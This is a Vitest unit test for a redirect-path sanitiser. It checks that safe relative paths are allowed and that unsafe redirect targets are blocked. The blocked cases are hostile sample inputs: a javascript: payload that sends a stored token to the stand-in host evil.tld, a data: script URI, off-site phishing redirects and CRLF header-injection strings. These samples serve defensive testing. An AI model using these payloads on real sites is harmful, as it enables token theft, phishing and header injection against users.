import { describe, expect, it } from "vitest";
import { sanitizeNextPath } from "@/lib/urlSafety";

describe("sanitizeNextPath (P0-2)", () => {
  it("allows safe same-origin relative paths", () => {
    expect(sanitizeNextPath("/projects")).toBe("/projects");
    expect(sanitizeNextPath("/projects/123?tab=logs#latest")).toBe("/projects/123?tab=logs#latest");
    expect(sanitizeNextPath("/deployments/abc")).toBe("/deployments/abc");
  });

  it.each([
    ["javascript:alert(1)"],
    ["JAVASCRIPT:fetch('https://evil.tld/?t='+localStorage.getItem('token'))"],
    ["data:text/html,<script>alert(1)</script>"],
    ["https://evil.tld/phish"],
    ["http://evil.tld/phish"],
    ["//evil.tld/phish"],
    ["///evil.tld"],
    ["/\\evil.tld"],
    ["\\evil.tld"],
    ["/projects\nSet-Cookie: a=b"],
    ["/projects\r\n"],
    [""],
    ["   "],
    [null],
    [undefined],
  ])("blocks unsafe redirect target %p", (unsafeTarget) => {
    expect(sanitizeNextPath(unsafeTarget as string | null | undefined, "/projects")).toBe("/projects");
  });
});
